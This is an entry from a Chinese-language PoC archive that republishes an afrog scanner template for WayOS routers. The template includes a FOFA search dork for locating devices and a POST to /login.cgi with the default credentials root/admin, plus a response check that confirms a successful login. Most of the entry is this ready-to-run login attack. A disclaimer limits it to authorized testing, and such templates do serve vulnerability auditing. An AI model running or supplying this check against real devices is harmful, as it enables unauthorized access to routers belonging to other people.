---
title: 'wayos-default-password: wayos-default-password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wayos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/wayos-default-password.yaml
biupoc_url: https://poc.biu.life/ti/x7eEp7KQrP1R_kL0FEWtD-KqUL9hZTGdtTFo0exP-1CeSJm-usQvP5PRdh6DQIBUfDAC
references:
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/wayos-ac-centralized-management-system-default-weak-password.yaml
- https://en.wayos.com/wifi6-ax3000-cloud-managed-smart-wifi-router-multiple-wan-multiple-ssid-behavior-management-fbm-298ax
---

# wayos-default-password: wayos-default-password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x7eEp7KQrP1R_kL0FEWtD-KqUL9hZTGdtTFo0exP-1CeSJm-usQvP5PRdh6DQIBUfDAC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wayos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa "wayos"

## PoC

```yaml
id: wayos-default-password

info:
  name: wayos-default-password
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa "wayos"
  tags: wayos,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login.cgi
      body: |
        user=root&password=admin&Submit=%E7%99%BB+%E9%99%86
    expression: response.status == 200 && response.body.bcontains(b"window.open('index.htm?_")
expression: r0()
```

独立文件：[`pocs/2025/2025_wayos-default-password-wayos-default-password.yaml`](../../pocs/2025/2025_wayos-default-password-wayos-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/wayos-default-password.yaml
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/wayos-ac-centralized-management-system-default-weak-password.yaml
- https://en.wayos.com/wifi6-ax3000-cloud-managed-smart-wifi-router-multiple-wan-multiple-ssid-behavior-management-fbm-298ax
